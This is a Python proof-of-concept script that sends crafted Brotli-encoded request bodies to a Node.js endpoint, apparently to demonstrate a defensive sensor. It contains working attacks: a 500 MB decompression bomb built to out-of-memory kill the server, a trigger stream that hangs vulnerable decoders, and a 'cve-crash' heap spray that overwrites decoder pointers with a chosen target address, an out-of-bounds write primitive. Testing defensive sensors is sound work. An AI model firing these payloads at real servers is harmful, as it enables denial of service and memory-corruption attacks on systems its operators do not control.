#!/usr/bin/env python3
"""attack-node2shell.py — fire a Brotli-encoded request body at a Node.js
endpoint, in one of two shapes:

  --mode signature (default): send a tiny stream whose first 16 bytes match
    the sensor's demo signature.  Proves sensor DETECT/BLOCK on the signature
    layer.  Does NOT crash Node -- it's a format error either way.

  --mode bomb --bomb-mb N: send a Brotli DECOMPRESSION BOMB that decodes to
    N megabytes of zeros.  A Node server running under a strict memory
    budget (e.g. systemd-run --scope -p MemoryMax=128M) OOM-kills itself
    while allocating the output Buffer.  The sensor's byte-flip in block
    mode invalidates the WBITS header before Brotli starts reading the
    bomb body, so the decoder rejects the stream and no allocation
    happens -- Node survives, request returns HTTP 400.

The bomb variant is NOT the CVE-2026-111497 OOB-write exploit chain
(that requires a per-binary ROP sequence -- out of scope for this demo
PoC, see PLAN.md).  It is a DoS that produces the same measurable
sensor effect -- crash-without-sensor, survive-with-sensor -- and the
sensor's defense mechanism (signature-prefix byte-flip) is identical.

Bomb generation requires `node` on the attacker (used to produce a valid
Brotli stream via the Node zlib binding).  If attacker-side Node is
unavailable, pass --bomb-cache-file to send a pre-generated bomb file.
"""
import argparse, subprocess, sys, requests, os

SIGNATURE_MODE_PREFIX = bytes.fromhex("4e324853454e534f52504f4330303030")
BOMB_SIG_HEX         = "cbffff3ff82700e2b14020f7fe8fffff"  # first 16 bytes of
                                                          # brotliCompressSync
                                                          # (Buffer.alloc(N, 0))

# Public PoC "13-byte" trigger (actually 12 bytes + 1 pad).  Public source:
# syrex1013/CVE-2026-111497-node2shell poc.py craft_oob_write().  Stream
# declares NBLTYPESI=2 and drains block_length[1] via one insert-copy command;
# on the brotli bundle shipped with Node 26.8.2 (tag 1.2.0) this hangs; on the
# Node 20/22/24 bundles (1.0.9 / 1.1.0 / 1.2.0) the decoder stops at
# NEEDS_MORE_INPUT with avail_in=0 instead -- confirmed by running the hex
# through libbrotlidec v1.1.0.  NB: NBLTYPES=2 means num_block_types[1]=2 in
# the decoder state, so this stream does NOT satisfy the sensor's
# nbt[tree]<=1 precondition.  Kept as a reference, not as the trigger.
CVE_TRIGGER_13B      = bytes.fromhex("900040040100400405010140" + "00")

# Our own NBLTYPES_L=1 trigger.  See build-trigger-stream.py.
import pathlib, struct
_HERE = pathlib.Path(__file__).resolve().parent
TRIGGER_LITERAL_PATH = _HERE / "trigger-literal.br"


def craft_controlled_oob(target_addr: int = 0, spray_size: int = 256*1024) -> bytes:
    """Adapted from syrex1013/CVE-2026-111497-node2shell poc.craft_controlled_oob,
    confirmed byte-for-byte compatible with Node 22.22.0's bundled brotli 1.1.0:
      buffer.u8[0]  at state+0x48 (empirically verified)
      ringbuffer    at state+0x88  (= buffer.u8 + 64)
      ringbuffer_end  state+0x90
      htree_command   state+0x98
    The 13-byte craft_oob_write leaves the decoder in COMMAND_BEGIN with
    block_length[1]==0 and num_block_types[1]==2. The spray feeds the 'copy
    tail into buffer' path (decode.c:2370-2378) which has an unbounded
    buffer_length++ -- spray[8]=0x3F corrupts buffer_length's low byte to
    0x3F, next ++ brings it to 0x40=64, so subsequent byte writes land at
    buffer.u8[64] = ringbuffer (8 bytes) and beyond.
    With target_addr=0, the next deref of ringbuffer is NULL -> SIGSEGV. """
    trigger = CVE_TRIGGER_13B
    spray = bytearray(spray_size)
    spray[0:8]   = b"\x00" * 8                       # buffer.u8 (benign)
    spray[8]     = 0x3F                              # buffer_length low byte
    packed = struct.pack("<Q", target_addr)
    spray[9:17]  = packed                            # ringbuffer
    spray[17:25] = packed                            # ringbuffer_end
    spray[25:33] = packed                            # htree_command
    spray[33:41] = packed                            # context_lookup
    spray[41:49] = packed                            # context_map_slice
    spray[49:57] = packed                            # dist_context_map_slice
    return bytes(trigger) + bytes(spray)

def build_signature_stream(tail_len: int) -> bytes:
    """A stream whose first 16 bytes match the sensor's demo signature,
    followed by harmless padding.  Not a valid Brotli stream."""
    return SIGNATURE_MODE_PREFIX + (b"\x00" * tail_len)

def build_bomb(mb: int, cache_dir: str = "/tmp") -> bytes:
    """Produce (or load cached) Brotli stream decoding to N MB of zeros,
    using attacker-side Node's zlib binding."""
    cached = os.path.join(cache_dir, f"n2s-bomb-{mb}mb.br")
    if os.path.exists(cached):
        with open(cached, "rb") as f:
            return f.read()
    js = (f'const z=require("zlib"),fs=require("fs");'
          f'const src=Buffer.alloc({mb}*1024*1024,0);'
          f'const out=z.brotliCompressSync(src);'
          f'process.stdout.write(out);')
    r = subprocess.run(["node", "-e", js], capture_output=True, timeout=120)
    if r.returncode != 0 or len(r.stdout) == 0:
        print("node compress failed:", r.stderr.decode()[:300], file=sys.stderr)
        sys.exit(1)
    with open(cached, "wb") as f:
        f.write(r.stdout)
    return r.stdout

def load_cache(path: str) -> bytes:
    with open(path, "rb") as f:
        return f.read()

def main():
    ap = argparse.ArgumentParser(description=__doc__,
         formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", nargs="?", default="http://192.0.2.5:18080/decode")
    # cve-public is the default because the NBLTYPES_L=1 "cve" build is
    # empirically rejected with BLOCK_LENGTH_1 on Node 22.22.0's bundled brotli
    # before DecodeLiteralBlockSwitch is reached; the public PoC with NBLTYPES_I=2
    # fires command(safe) through the streaming infinite-loop path instead.
    # See demo/TRIGGER-STREAM-STATUS.md.
    ap.add_argument("--mode",
                    choices=["signature", "bomb", "cve", "cve-public", "cve-crash"],
                    default="cve-public")
    ap.add_argument("--crash-spray-kb", type=int, default=256,
                    help="cve-crash mode: spray size in KB (default 256)")
    ap.add_argument("--crash-target-addr", type=lambda s: int(s, 0), default=0,
                    help="cve-crash mode: address to steer ringbuffer at (default 0 = NULL)")
    ap.add_argument("--bomb-mb", type=int, default=500,
                    help="decompressed bomb size in MB (default 500)")
    ap.add_argument("--bomb-cache-file",
                    help="use a pre-generated bomb .br file instead of calling node")
    ap.add_argument("--tail", type=int, default=64,
                    help="tail bytes in signature mode (default 64)")
    args = ap.parse_args()

    if args.mode == "signature":
        body = build_signature_stream(args.tail)
        sig_hex = SIGNATURE_MODE_PREFIX.hex()
    elif args.mode == "bomb":
        if args.bomb_cache_file:
            body = load_cache(args.bomb_cache_file)
        else:
            body = build_bomb(args.bomb_mb)
        sig_hex = BOMB_SIG_HEX
    elif args.mode == "cve-public":
        body = CVE_TRIGGER_13B
        sig_hex = CVE_TRIGGER_13B.hex()
    elif args.mode == "cve-crash":
        body = craft_controlled_oob(args.crash_target_addr,
                                    args.crash_spray_kb * 1024)
        sig_hex = body[:16].hex()
    else:  # cve (our NBLTYPES_L=1 build)
        if not TRIGGER_LITERAL_PATH.exists():
            print(f"[!] {TRIGGER_LITERAL_PATH} missing -- run build-trigger-stream.py",
                  file=sys.stderr)
            sys.exit(1)
        body = TRIGGER_LITERAL_PATH.read_bytes()
        sig_hex = body[:16].hex()

    print(f"[*] mode={args.mode}  body_len={len(body)}  first_16={sig_hex}")
    print(f"[*] POST {args.url}  Content-Encoding: br")
    # Short timeout for CVE modes because a vulnerable server hangs indefinitely
    # (or dies -- cve-crash expects the connection to drop).
    timeout = 5 if args.mode in ("cve", "cve-public", "cve-crash") else 30
    try:
        r = requests.post(args.url,
            headers={"Content-Type": "application/json", "Content-Encoding": "br"},
            data=body, timeout=timeout)
        print(f"[*] status={r.status_code}  resp_len={len(r.text)}")
        if r.text:
            print(f"[*] resp_tail: {r.text[:200]}")
    except requests.exceptions.ConnectionError as e:
        print(f"[*] ConnectionError ({e.__class__.__name__}) -- likely server died")
    except requests.exceptions.ReadTimeout:
        print(f"[*] ReadTimeout after {timeout}s -- server is HUNG (CVE confirmed on unpatched)")

if __name__ == "__main__":
    main()
